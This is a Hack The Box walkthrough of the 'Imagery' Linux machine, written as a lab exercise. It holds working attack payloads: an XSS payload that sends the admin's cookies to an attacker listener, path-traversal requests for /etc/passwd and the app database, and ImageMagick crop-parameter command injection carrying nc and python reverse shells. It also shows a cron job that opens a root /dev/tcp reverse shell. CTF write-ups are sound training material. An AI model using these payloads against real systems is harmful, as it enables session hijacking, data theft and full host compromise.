---
title: 'HTB Imagery: Linux Machine Writeup'
description: 'HTB Imagery Linux Machine writeup: stored XSS, LFI, ImageMagick command injection, bruteforced AES backup file and Charcoal CLI privilege escalation.'
date: 2026-12-19
last_modified_at: 2026-12-19
categories:
- Walkthroughs
tags:
- htb
- challenge
- walkthrough
- imagery
- linux
- xss
- lfi
- command-injection
- aes
- privilege-escalation
author: Nab6eel
layout: post
image: /assets/img/posts/htb-imagery/cover.png
target_type: Machine
os: Linux
difficulty: Medium
---

This is my first htb machine which is built for just fun and understanding i learned most stuff while building because i built this as starting point of my journey and htb accepted it as their own and keep the fuel on :)

> Machine: [Imagery](https://app.hackthebox.com/machines/Imagery) (HTB)

## Difficulty: Medium

## Introduction

Imagery is a well-built image management application: clean, usable, and seemingly secure. With a polished interface, limited exposed services, and modern tooling under the hood, it reflects the kind of system most teams would trust in production.

But trust built on appearance is fragile. While Imagery may seem hardened, it hides a chain of small, realistic flaws. Each one by itself is minor: a bug report form, a log viewer, a crop tool: but together, they become a full compromise, demonstrating how assumptions about safety can be quietly broken over time. To root the path is through a chain of subtle missteps. At the center is a backup file secured with AES encryption, but its strength is undercut by a weak, easily brute-forced password. Cracking it reveals credentials tied to a custom utility called Charcoal . With these in hand, the attacker harnesses the tool’s internal functions to escalate their access:culminating in full root ownership of the system.

Vulnerability Summary:

- Blind Stored Cross-Site Scripting (XSS) Vector: Bug report form Flaw: User input is stored and rendered without sanitization Impact: JavaScript runs in admin’s session, leading to session hijack Real-World Tie-In: Internal admin tools often lack proper XSS protections

- Local File Inclusion (LFI) Vector: Admin panel log downloader Flaw: No validation on log path Impact: Attacker reads sensitive files like app.py , db.json Real-World Tie-In: Developer features like log viewers often become overlooked attack surfaces

- Command Injection via ImageMagick Vector: Crop tool available to testuser Flaw: Crop parameters passed directly to shell with shell=True Impact: Remote Code Execution (RCE) as user web Real-World Tie-In: Image processing tools are often trusted too much when connected to user input

- Bruteforcing AES encrypted backup file using a wordlist Vector: Backup file stored in /var/backup Flaw: Using weak password for a backup file Impact: Getting system userpassword Real-World Tie-In: Some developers leave backup files with weak passwords in development module.

- Misuse of backup feature in Charcol CLI Vector: Cronjob for automatic backup Flaw: Not validating user inputs Impact: Getting root user shell Real-World Tie-In: Many enterprise allow automated backup process.

# Writeup

# Enumeration

Before beginning, make sure to add the following entry to your /etc/hosts file: 10.10.x.x imagery.htb

## Nmap

```
nmap imagery.htb  -T4 -A -sVC 
```

```
┌──(kali㉿kali)-[~/htb/imagery]
└─$ nmap imagery.htb  -T4 -A -sVC -p-
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-16 15:52 EDT
Nmap scan report for imagery.htb 
Host is up (0.00045s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.7p1 Ubuntu 7ubuntu4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 35:94:fb:70:36:1a:26:3c:a8:3c:5a:5a:e4:fb:8c:18 (ECDSA)
|_  256 c2:52:7c:42:61:ce:97:9d:12:d5:01:1c:ba:68:0f:fa (ED25519)
8000/tcp open  http    Werkzeug httpd 3.1.3 (Python 3.12.7)
|_http-title: Image Gallery
|_http-server-header: Werkzeug/3.1.3 Python/3.12.7
MAC Address: 00:0C:29:37:31:5E (VMware)
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

From the results, we can see two services running:

1. SSH on port 22

1. A Python web application on port 8000 using Werkzeug httpd 3.1.3

Both services appear to be up to date. The scan also confirms this is a Linux machine.

Since we don't have SSH credentials, we'll focus on investigating the web application running on port 8000.

## Web Application

![](/assets/img/posts/htb-imagery/e78a47ac-6f54-40cf-8ea1-dee6e68457d5.png)

The homepage features a clean interface with Login and Register options

![](/assets/img/posts/htb-imagery/image.png)

I found two potential usernames: Jane Doe and John Smith. These might be useful for future reference. Before moving forward, I started using dirsearch to enumerate directories and fuff for subdomain enum.

## fuff - Subdomain Enum

```
ffuf -u http://imagery.htb:8000 -w /usr/share/wordlists/dirb/big.txt -H 'HOST:FUZZ.imagery.htb' -t 100 -fw 54097 -fs 162868
```

```
┌──(kali㉿kali)-[~/htb/imagery]
└─$ ffuf -u http://imagery.htb:8000 -w /usr/share/wordlists/dirb/big.txt -H 'HOST:FUZZ.imagery.htb' -t 100 -fw 54097 -fs 162868

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://imagery.htb:8000
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirb/big.txt
 :: Header           : Host: FUZZ.imagery.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 100
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response words: 54097
 :: Filter           : Response size: 162868
________________________________________________

:: Progress: [20469/20469] :: Job [1/1] :: 561 req/sec :: Duration: [0:00:43] :: Errors: 0 ::
```

No subdomain found.

## dirsearch

```
dirsearch -u http://imagery.htb:8000 -w /usr/share/wordlists/dirb/big.txt -t 50 
```

```
┌──(kali㉿kali)-[~/htb/imagery]
└─$ dirsearch -u http://imagery.htb:8000 -w /usr/share/wordlists/dirb/big.txt -t 50 
/usr/lib/python3/dist-packages/dirsearch/dirsearch.py:23: DeprecationWarning: pkg_resources is deprecated as an API. See https://setuptools.pypa.io/en/latest/pkg_resources.html
  from pkg_resources import DistributionNotFound, VersionConflict

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: php, aspx, jsp, html, js | HTTP method: GET | Threads: 50 | Wordlist size: 20469

Target: http://imagery.htb:8000/

[16:10:06] Starting: 
[16:10:42] 401 -   59B  - /images                                           
[16:10:50] 405 -  153B  - /login                                            
[16:10:50] 405 -  153B  - /logout                               
[16:11:11] 405 -  153B  - /register                                         
                                                                             
Task Completed
```

The scan reveals four routes: one returns a 401 Unauthorized status, while the others return 405 Method Not Allowed. This indicates there's an image access route that requires authentication. Let's return to exploring the web application.

Registerd a new user as Bob@bob and Login After login It shows a image upload feature which is interesting

![](/assets/img/posts/htb-imagery/image_1.png)

It explicity tells it only allows some formats only at max 1 mb Tryied breaking the validation with svg embedded payloads and (.svg.png) multi extension files both attempt is failed, system blocks it. Also next intresting point save files through url.

![](/assets/img/posts/htb-imagery/image_2.png)

I tried to connect to localhost from this endpoint but seems most of it is presently blocked as well.

![](/assets/img/posts/htb-imagery/Screenshot_2025-07-18_at_10-27-24_Image_Gallery.png)

![](/assets/img/posts/htb-imagery/image_3.png)

![](/assets/img/posts/htb-imagery/image_4.png)

![](/assets/img/posts/htb-imagery/0adea3c7-c0d6-49c6-98ea-c9f5e00cc539.png)

This try got a new error warnings that using port 8000 is blocked.

![](/assets/img/posts/htb-imagery/image_5.png)

Everytime got new error but this new error is interesting but i couldn't move forward with it.

![](/assets/img/posts/htb-imagery/image_6.png)

so stoped it and moved on.

no success so far like mostly restricted and sanitized.

![](/assets/img/posts/htb-imagery/3ff6db96-dcbe-4e2a-a4b5-279aa0bd7945.png)

Look like user have limited features or demo values showing. tried intresepting allowed featues download and delete and nothing interesting find. Finally saw a feature in footer as Report bug

![](/assets/img/posts/htb-imagery/image_7.png)

Submited an report and found an intresing feedback

![](/assets/img/posts/htb-imagery/77289029-a6b2-4f8b-be9a-eb531a60906c.png)

## XSS

If we can inject a XSS payload into the bug report, and the admin later views it in their browser, we may be able to steal their session cookie and hijack the admin session if there is a flaw in sanitization. so craft a payload and start listener on port 4444

```
nc -lvnp 4444
```

tried multiple payloads didnt get any connections untill this payload

```
<img src=x onerror="new Image().src='http://{IP}:4444/?c='+document.cookie">
```

src=x causes an error because x is not a valid image. onerror= triggers and runs JavaScript. new Image().src=... sends a GET request with document.cookie to your listener.

add the payload in the both bug name and description field submitted and waited for response:

```
──(kali㉿kali)-[~/htb/imagery]
└─$ nc -lnvp 4444
listening on [any] 4444 ...
GET /?c=session=eyJkaXNwbGF5SWQiOiJmOHAxMHV3MCIsImlzQWRtaW4iOnRydWUsInVzZXJuYW1lIjoiYWRtaW4ifQ.aHgZZA.wSjQzlIo4rddkTnR1xQvx4X7Up4 HTTP/1.1
```

Got a cookie value now we can change the cookie value using cookie editor extension in browser or manually in browser tools and refresh the page

Open DevTools (F12) → Application → Storage → Cookies Find the domain imagery.htb Replace the relevant cookie (e.g., session) with the stolen value Refresh the page,

Note: If the cookie is expired or invalid by the time it’s reused, simply resubmit the XSS payload via the bug report form and wait for the admin to trigger it again.

# Initial Foothold

-intial Foothold as admin

![](/assets/img/posts/htb-imagery/image_8.png)

![](/assets/img/posts/htb-imagery/transformed_0476ddd0-bc97-41c8-a0a3-d2c5dbd95dea.png)

After successfully hijacking the admin session via the stolen cookie, we gained access to the admin panel. From this interface, we observed the following key elements:

A list of three registered users:

1. admin@imagery.htb

1. testuser@imagey.htb

1. Bob@bob (our own user)

Functionality available to the admin:

- Download user activity logs

- View and delete users

- All the featues that bob user had

- View submitted bug reports: including the one we injected with the XSS payload

## LFi

Open up BrupSuite and started check some working of endpoint .

While exploring the admin panel, we discovered an endpoint used for downloading user activity logs:

```

/admin/get_system_log?log_identifier=admin@imagery.htb.log
```

![](/assets/img/posts/htb-imagery/Screenshot_2025-07-16_18_42_23.png)

By sending this request to Burp Repeater , we experimented with modifying the log_identifier parameter.

We observed the following:

- Replacing admin@imagery.htb.log with testuser@imagery.htb.log or Bob@bob.htb.log successfully returned their corresponding logs.

- The parameter is not sanitized or restricted to a fixed set of filenames.

This behavior strongly suggests a local file inclusion (LFI) vulnerability , as the server is directly reading and returning the contents of arbitrary files based on the user-supplied input.

This opens the door to:

- Accessing application source files

- Reading configuration or credential files

- Exposing sensitive logs, SSH keys, or even /etc/passwd

![](/assets/img/posts/htb-imagery/Screenshot_2025-07-16_18_48_01.png)

After multiple try we found /etc/passwd this ensure there is a LFi vulnerbality in the application

```
/admin/get_system_log?log_identifier=../../../../etc/passwd
```

From /etc/passwd we got two system users

- web

- root

During our initial enumeration, we identified that the web server was using Werkzeug:

```
Werkzeug/3.1.3 Python/3.12.7
```

This is a strong indicator that the application is likely built using Flask , as Werkzeug is Flask’s default WSGI web server used in development environments.

Given this, we assumed the project structure would follow Flask’s common layout, where the main entry point is often named:

- app.py

- main.py

- or located in an /app/ or /src/ directory

![](/assets/img/posts/htb-imagery/31cc61cf-87f5-4d24-83a8-36084f4d90c8.png)

```
/admin/get_system_log?log_identifier=../app.py 
```

Looks like ../app.py was enough for to get source code

## Source code analysis

### app.py

```
from flask import Flask, render_template
import os
import sys
from datetime import datetime
from config import *
from utils import _load_data, _save_data
from utils import *
from api_auth import bp_auth
from api_upload import bp_upload
from api_manage import bp_manage
from api_edit import bp_edit
from api_admin import bp_admin
from api_misc import bp_misc
```

From source code analysis we found out that:

There is a high chance of these files in the system

config.py ->Imported via: from config import *

utils.py ->Imported twice: from utils import _load_data, _save_data and from utils import *

Blueprint modules: These suggest a modular Flask application with routes grouped by feature.

api_auth.py → defines bp_auth

api_upload.py → defines bp_upload

api_manage.py → defines bp_manage

api_edit.py → defines bp_edit

api_admin.py → defines bp_admin

api_misc.py → defines bp_misc

### 1. Insecure Session Handling

- Observation : The session cookie is set with HttpOnly=False

- Impact : Allows JavaScript (via XSS) to access session cookies

### 2. Use of db.json as Database

- Observation : The application uses a flat db.json file for storing users and logs

- Impact: If Readable through LFi then reveals all user passwords

### 3. Brute-force Protection

- Observation: Login rate-limited to 5 attempts/minute

- Impact: Prevents traditional brute-force attacks

- That is we got Test user’s account blocked

### 4. Flawed LFI Filtering

- Observation : The /admin/get_system_log route uses weak logic to filter filenames

### 5. File Upload & MIME Type Checking

- Observation : Uploads are filtered by both file extension and MIME type

- Effect : Prevents uploading and executing dangerous file types (e.g., .php , .svg )

### 6. Use of Imagemagick & ExifTool

- Observation: These tools are called via CLI with user input

- Impact: Known RCE risks if used without sanitization

![](/assets/img/posts/htb-imagery/image_9.png)

### 7. SSRF protections

- Observation: Application Explicity blocks attempt to connection to localhost or or other ip’s in the code . Also blocking access to some specific ports too.

- Impact: Blocking most of attempts.

### Accessing SSH private key

Tryied to accessing SSH Key through LFi from web user account was not successful.

### Accessing db.json:

```
/admin/get_system_log?log_identifier=../db.json
```

Collected MD5 hash from database and try to crack it using https://crackstation.net

got testuser@Imagery.htb password, admin password shouldnt be cracked by crackstation.

### Accessing Test User’s account:

![](/assets/img/posts/htb-imagery/image_10.png)

We already got most features enabled in testuser’s account. During our source code analysis , we confirmed the use of ImageMagick for image processing tasks (crop, convert, etc.). This prompted an investigation into known RCE vulnerabilities.

investigation into known RCE vulnerabilities.

We tested several known ImageMagick vulnerabilities, including:

- CVE-2016-3714

- CVE-2022-44268

Unfortunately, we hit several blockers:

- The exact version of ImageMagick in use was unknown.

- Most of these CVEs rely on malicious SVG files , which are explicitly blocked by the server .

- MIME type and extension checks were enforced, shutting down upload-based payloads.

Despite trying all major features and upload paths, we hit a dead end. Nothing was clearly exploitable.

So go back to check what we missed?

Source code analysis(2):

In page api_edit.py

Found this block of code using Shell=True, which is interesting.

![](/assets/img/posts/htb-imagery/image_11.png)

### Risk of Command Injection via shell=True

- Observation : User input is passed directly into subprocess.run(..., shell=True)

- Impact : High risk of remote command execution (RCE)

```
  try:
        unique_output_filename = f"transformed_{uuid.uuid4()}.{original_ext}"
        output_filename_in_db = os.path.join('admin', 'transformed', unique_output_filename)
        output_filepath = os.path.join(UPLOAD_FOLDER, output_filename_in_db)
        if transform_type == 'crop':
            x = str(params.get('x'))
            y = str(params.get('y'))
            width = str(params.get('width'))
            height = str(params.get('height'))
            command = f"{IMAGEMAGICK_CONVERT_PATH} {original_filepath} -crop {width}x{height}+{x}+{y} {output_filepath}"
            process = subprocess.run(command, capture_output=True, text=True, shell=True, check=True)
        elif transform_type == 'rotate':
            degrees = str(params.get('degrees'))
            command = [IMAGEMAGICK_CONVERT_PATH, original_filepath, '-rotate', degrees, output_filepath]
            process = subprocess.run(command, capture_output=True, text=True, check=True)
        elif transform_type == 'saturation':
            value = str(params.get('value'))
            command = [IMAGEMAGICK_CONVERT_PATH, original_filepath, '-modulate', f"100,{float(value)*100},100", output_filepath]
            process = subprocess.run(command, capture_output=True, text=True, check=True)
        elif transform_type == 'brightness':
            value = str(params.get('value'))
            command = [IMAGEMAGICK_CONVERT_PATH, original_filepath, '-modulate', f"100,100,{float(value)*100}", output_filepath]
            process = subprocess.run(command, capture_output=True, text=True, check=True)
        elif transform_type == 'contrast':
            value = str(params.get('value'))
            command = [IMAGEMAGICK_CONVERT_PATH, original_filepath, '-modulate', f"{float(value)*100},{float(value)*100},{float(value)*100}", output_filepath]
            process = subprocess.run(command, capture_output=True, text=True, check=True)
```

It take strings as values rather int or float, it send command into cmd as

```
 "convert {filepath} -crop {width}x{height}+{x}+{y} {output_path}"
subprocess.run(cmd, shell=True)
```

- This command is built by directly concatenating user input ( width , height , x , y ) into a shell command string.

- Then it's executed with shell=True , which passes the string directly to the shell .

- No sanitization or escaping is done: so a crafted payload can inject arbitrary shell commands .

### Payload idea:

```

width=100;nc 192.168.142.130 4444 -e /bin/bash;

this turns into:

convert image.png -crop 100;x nc 192.168.142.130 4444 -e /bin/bash; x+100+100 out.png
```

So open up Burpsuit and capture the crop convert function endpoint

![](/assets/img/posts/htb-imagery/Screenshot_2025-07-17_09_48_17.png)

## ideal payload:

For payload to work we need:

1. Session cookie

1. Json formated data

1. Valid payload

1. An image id

start the nc -lvnp {port} before trying obtain reverse shell

```
curl -X POST http://imagery.htb:8000/apply_visual_transform \
  -H "Content-Type: application/json" \
  -H "Cookie: session=.eJxljDsKgDAQRO8ydQo_CJLO0lPIQhJZiFGyCaLi3VVsBLuZ4c07YFgWT1tvoNHmtFf13ECBpTMTB2hHXqzCHHnkQH6gZx6-L9cuZZHXAj-K5Q3QKea_JIuNgSZ7O15M4TMlK-mpOC-5_zq-.aHj-1w.idihHmCQmh7CU4Tljv4sG3sbz28" \
  -d '{
    "imageId": "a6a8ed61-f14e-44e2-8cf7-6bea3c6ef401",
    "transformType": "crop",
    "params": {
      "x": 0,
      "y": 0,
      "width": "800;nc 192.168.142.130 4444 -e /bin/bash;",
      "height": 500
    }
  }'
```

But it failed.

```
convert: invalid argument for option `-crop': 800;nc 192.168.142.130 4444 -e /bin/bash;x500+0+0 @ error/convert.c/ConvertImageCommand/1157.
```

...means ImageMagick is trying to parse the entire string 800;nc... as part of the crop dimension, and it's failing because it's expecting a clean format like 800x500+0+0.

So that we have to craft a perfect one.

after many trial and errors we got this one.

```
curl -X POST http://imagery.htb:8000/apply_visual_transform \
-H "Content-Type: application/json" \
-H "Cookie: session=.eJxljDsKgDAQRO8ydQo_CJLO0lPIQhJZiFGyCaLi3VVsBLuZ4c07YFgWT1tvoNHmtFf13ECBpTMTB2hHXqzCHHnkQH6gZx6-L9cuZZHXAj-K5Q3QKea_JIuNgSZ7O15M4TMlK-mpOC-5_zq-.aHkHjA.GZn5e9IWwx2FRZ6LurqcHsWTMC4" \
-d '{
"imageId": "a6a8ed61-f14e-44e2-8cf7-6bea3c6ef401",
"transformType": "crop",
"params": {
"x": 0,
"y": 0,
"width": "800;rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {IP} 4444 >/tmp/f; #",
"height": 500
}
}'

{"message":"Image transformation failed: convert:  `800' @ error/convert.c/ConvertImageCommand/3231.\n/bin/sh: 1: rm: not found\n/bin/sh: 1: mkfifo: not found\n/bin/sh: 1: cat: not found\n/bin/sh: 1: nc: not found","success":false}
```

This show that the system doesnt have mkfifo or nc doesnt installed, also it was a good news payload worked.

so we have to find a payload that which system have installed packages, t is a python server so that obviously python will be installed in the system

## Working payload:

```
curl -X POST http://imagery.htb:8000/apply_visual_transform \
  -H "Content-Type: application/json" \
  -H "Cookie: session=.eJxljDsKgDAQRO8ydQo_CJLO0lPIQhJZiFGyCaLi3VVsBLuZ4c07YFgWT1tvoNHmtFf13ECBpTMTB2hHXqzCHHnkQH6gZx6-L9cuZZHXAj-K5Q3QKea_JIuNgSZ7O15M4TMlK-mpOC-5_zq-.aHkHjA.GZn5e9IWwx2FRZ6LurqcHsWTMC4" \
  -d '{                                               
    "imageId": "a6a8ed61-f14e-44e2-8cf7-6bea3c6ef401",
    "transformType": "crop",
    "params": {
      "x": 0,
      "y": 0,
      "width": "800;python3 -c '\''import socket,os,pty;s=socket.socket();s.connect((\"{IP}\",1234));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/bash\")'\'';#",
      "height": 500
    }
  }'
```

make sure to change ip, imageID, and session cookie as your environment.

Note: If the payload not working it might be broken the json format when copy pasting, just restructure the payload to work.

### Shell as Web

```
┌──(kali㉿kali)-[~/htb/imagery]
└─$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [192.168.142.130] from (UNKNOWN) [192.168.142.194] 60518
bash: groups: command not found
Command 'lesspipe' is available in the following places
 * /bin/lesspipe
 * /usr/bin/lesspipe
The command could not be located because '/bin:/usr/bin' is not included in the PATH environment variable.
lesspipe: command not found
Command 'dircolors' is available in the following places
 * /bin/dircolors
 * /usr/bin/dircolors
The command could not be located because '/usr/bin:/bin' is not included in the PATH environment variable.
dircolors: command not found
web@Imagery:~/web$ 
```

We got a shell as Web user!!!

but look like the shell doenst have PATH environment variable setted.

so we will add it. And make shell stable

```
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
python3 -c 'import pty; pty.spawn("/bin/bash")'
Ctrl+Z
stty raw -echo
fg
export TERM=xter
```

```
web@Imagery:~/web$ id
id
uid=1001(web) gid=1001(web) groups=1001(web)
web@Imagery:~/web$ 
```

user.txt

```
web@Imagery:~$ ls
ls
user.txt  web
web@Imagery:~$ 
```

# Privilege Escalation

1. Charcoal CLI

```
web@Imagery:~$ sudo -l
Matching Defaults entries for web on Imagery:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User web may run the following commands on Imagery:
    (ALL) NOPASSWD: /usr/local/bin/charcol
web@Imagery:~$ 
```

```
web@Imagery:~$ sudo /usr/local/bin/charcol

  ░██████  ░██                                                  ░██ 
 ░██   ░░██ ░██                                                  ░██ 
░██        ░████████   ░██████   ░██░████  ░███████   ░███████  ░██ 
░██        ░██    ░██       ░██  ░███     ░██    ░██ ░██    ░██ ░██ 
░██        ░██    ░██  ░███████  ░██      ░██        ░██    ░██ ░██ 
 ░██   ░██ ░██    ░██ ░██   ░██  ░██      ░██    ░██ ░██    ░██ ░██ 
  ░██████  ░██    ░██  ░█████░██ ░██       ░███████   ░███████  ░██ 
                                                                    
                                                                    
                                                                    
Charcol The Backup Suit - Development edition 1.0.0


Charcol is already set up.
To enter the interactive shell, use: charcol shell
To see available commands and flags, use: charcol help
web@Imagery:~$ sudo charcol shell
Enter your Charcol master passphrase (used to decrypt stored app password): 
```

```
web@Imagery:~$ sudo charcol help
usage: charcol [--quiet] [-R] {shell,help} ...

Charcol: A CLI tool to create encrypted backup zip files.

positional arguments:
  {shell,help}          Available commands
    shell               Enter an interactive Charcol shell.
    help                Show help message for Charcol or a specific command.

options:
  --quiet               Suppress all informational output, showing only warnings and errors.
  -R, --reset-password-to-default
                        Reset application password to default (requires system password verification).
web@Imagery:~$ sudo charcol -R

Attempting to reset Charcol application password to default.
[2025-08-03 18:26:05] [INFO] System password verification required for this operation.
Enter system password for user 'web' to confirm: 
```

To further more use the application we need either master passphrase or system user password which we dont have access to right now. Tried reusing aleady gotten tempuser password not worked.

Enumerating Further on the system

1. web_20250801_062744.zip.aes

```
web@Imagery:/var/backup$ ls -la
total 176
drwxr-xr-x  2 root root  .
drwxr-xr-x 14 root root  ..
-rw-rw-r--  1 root root web_20250801_062744.zip.aes
web@Imagery:/var/backup$ 
```

Looks like it old backup file of web application which is encrypted using aes if the password is weak the we can crack the aes encryption for further checking download application to our system

```
┌──(kali㉿kali)-[~/htb/imagery]
└─$ file web_20250801_062744.zip.aes
web_20250801_062744.zip.aes: AES encrypted data, version 2, created by "pyAesCrypt 6.1.1"
```

On checking on the application we found that file encrypted using pyAesCrypt 6.1.1 v2 so that we have to find a way to crack the file encryption.

I used this script from github to brutforce the file password. Or you can create a custom script which supports pyAesCrypt 6.1.1 v2 to brutforce file encryption. Or you can use any other method.

```
git clone https://github.com/Nabeelcn25/dpyAesCrypt.py.git
```

And installed dependency's for the script to work.

```
┌──(kali㉿kali)-[~/htb/imagery/dpyAesCrypt.py]
└─$ python3 dpyAesCrypt.py ../web_20250801_062744.zip.aes /usr/share/wordlists/rockyou.txt -t 100

[🔐] dpyAesCrypt.py – pyAesCrypt Brute Forcer

[🔎] Starting brute-force with 100 threads...
parameter is no longer used, and might be removed in a future version
[🔄] Progress: ░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░ 0.01% | ETA: 17:08:42 | Tried 1965/14344392

[✅] Password found: <REDACTED>
🔓 Decrypt the file now? (y/n): y
[📁] File decrypted successfully as: web_20250803_184944.zip
```

Unzip the file:

```
unzip web_20250801_062744.zip.aes
```

After unzip the file findout db.json file more users than we seen already

```

 {
            "username": "mark@imagery.htb",
            "password": "01c3d2e5bdaf6134cec0a367cf53e535",
            "displayId": "868facaf",
            "isAdmin": false,
            "failed_login_attempts": 0,
            "locked_until": null,
            "isTestuser": false
        },
        {
            "username": "web@imagery.htb",
            "password": "84e3c804cf1fa14306f26f9f3da177e0",
            "displayId": "7be291d4",
            "isAdmin": true,
            "failed_login_attempts": 0,
            "locked_until": null,
            "isTestuser": false
        }
```

web@imagery.htb which is intresting user also have admin privilage in web application "isAdmin": true We are able to crack the the both user hashes , so we can try these password on charcol CLI to move forward on the application.

```
web@Imagery:~$ sudo charcol -R

Attempting to reset Charcol application password to default.
[2025-08-03 19:34:48] [INFO] System password verification required for this operation.
Enter system password for user 'web' to confirm: 

[2025-08-03 19:35:11] [INFO] System password verified successfully.
Removed existing config file: /root/.charcol/.charcol_config
Charcol application password has been reset to default (no password mode).
Please restart the application for changes to take effect.
```

It Worked now reset the application password.

After that ran application again and got this prompt, so selected enter for easy movement

```

web@Imagery:~$ sudo charcol shell

First time setup: Set your Charcol application password.
Enter '1' to set a new password, or press Enter to use 'no password' mode: 
Are you sure you want to use 'no password' mode? (yes/no): yes
[2025-08-03 19:37:23] [INFO] Default application password choice saved to /root/.charcol/.charcol_config
Using 'no password' mode. This choice has been remembered.
Please restart the application for changes to take effect.
web@Imagery:~$ 
```

```
web@Imagery:~$ sudo charcol shell

  ░██████  ░██                                                  ░██ 
 ░██   ░░██ ░██                                                  ░██ 
░██        ░████████   ░██████   ░██░████  ░███████   ░███████  ░██ 
░██        ░██    ░██       ░██  ░███     ░██    ░██ ░██    ░██ ░██ 
░██        ░██    ░██  ░███████  ░██      ░██        ░██    ░██ ░██ 
 ░██   ░██ ░██    ░██ ░██   ░██  ░██      ░██    ░██ ░██    ░██ ░██ 
  ░██████  ░██    ░██  ░█████░██ ░██       ░███████   ░███████  ░██ 
                                                                    
                                                                    
                                                                    
Charcol The Backup Suit - Development edition 1.0.0

[2025-08-03 19:39:13] [INFO] Entering Charcol interactive shell. Type 'help' for commands, 'exit' to quit.
charcol> 
```

We got a prompt shell as charcol So further checking the application used help command which shows all usage of application.

```
charcol> help
```

```

  Automated Jobs (Cron):
    auto add --schedule "<cron_schedule>" --command "<shell_command>" --name "<job_name>" [--log-output <log_file>]
      Purpose: Add a new automated cron job managed by Charcol.
      Verification:
        - If '--app-password' is set (status 1): Requires Charcol application password (via global --app-password flag).
        - If 'no password' mode is set (status 2): Requires system password verification (in interactive shell).
      Security Warning: Charcol does NOT validate the safety of the --command. Use absolute paths.
      Examples:
        - Status 1 (encrypted app password), cron:
          CHARCOL_NON_INTERACTIVE=true charcol --app-password <app_password> auto add \
          --schedule "0 2 * * *" --command "charcol backup -i /home/user/docs -p <file_password>" \
          --name "Daily Docs Backup" --log-output <log_file_path>
        - Status 2 (no app password), cron, unencrypted backup:
          CHARCOL_NON_INTERACTIVE=true charcol auto add \
          --schedule "0 2 * * *" --command "charcol backup -i /home/user/docs" \
          --name "Daily Docs Backup" --log-output <log_file_path>
        - Status 2 (no app password), interactive:
          auto add --schedule "0 2 * * *" --command "charcol backup -i /home/user/docs" \
          --name "Daily Docs Backup" --log-output <log_file_path>
          (will prompt for system password)
```

This function got my eye it automated backup function which using cronjob for this, if we can manupulate the cron to run a reverse shell script we will get shell root, because application running with sudo privilege. So crafted a payload run in cron

```
auto add --schedule "* * * * *" --command "/bin/bash -c 'exec 5<>/dev/tcp/{IP}/4444;cat <&5 | while read line; do $line 2>&5 >&5; done'" --name "revshell"
```

It asked for systemuser password again to run the cronjob so given that password to satisfy the application

```
charcol> auto list
[2025-08-03 19:53:07] [INFO] Charcol-managed auto jobs:
[2025-08-03 19:53:07] [INFO]   ID: 29f6d8ea-454b-4600-8a04-097c6d79c5c2
[2025-08-03 19:53:07] [INFO]   Name: revshell
[2025-08-03 19:53:07] [INFO]   Command: * * * * * CHARCOL_NON_INTERACTIVE=true /bin/bash -c 'exec 5<>/dev/tcp/192.168.142.130/4444;cat <&5 | while read line; do $line 2>&5 >&5; done'
[2025-08-03 19:53:07] [INFO] ------------------------------
```

and waited for cron to work also started

```
nc -lnvp 4444
```

Got Revshell!

```
──(kali㉿kali)-[~/htb/imagery/dpyAesCrypt.py/web]
└─$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [192.168.142.130] from (UNKNOWN) [192.168.142.194] 42152
id
uid=0(root) gid=0(root) groups=0(root)
ls
root.txt
```

## What We Learned from Imagery

The Imagery machine offered a realistic scenario that demonstrates how even a seemingly well-built and feature-rich image management platform can collapse under overlooked security details. Through this machine, we explored multiple attack vectors, from web-based vulnerabilities to system-level misconfigurations.

### Key Takeaways:

- Client-side flaws like stored XSS can escalate into full session hijacking when admin interactions are involved: proving how frontend bugs can impact backend security.

- A log file download flaw allowed for LFi (Local File inclusion) sensitive information leakage, which laid the groundwork for account enumeration and deeper analysis.

- Despite the use of security controls like MIME filtering and brute-force lockdowns, source code analysis helped us bypass user role restrictions and understand the backend logic.

- ImageMagick in unsanitized shell contexts, led to command injection : a critical reminder that secure configuration and input sanitization are essential.

- Privilege escalation using the automatic backup intended function

### Final Thought:

Imagery teaches us that layered security is more than patching software; it requires secure-by-design thinking , careful code audits, and assuming that every input could be hostile. A single flaw can unravel the entire system: especially when privilege boundaries are not strongly enforced.
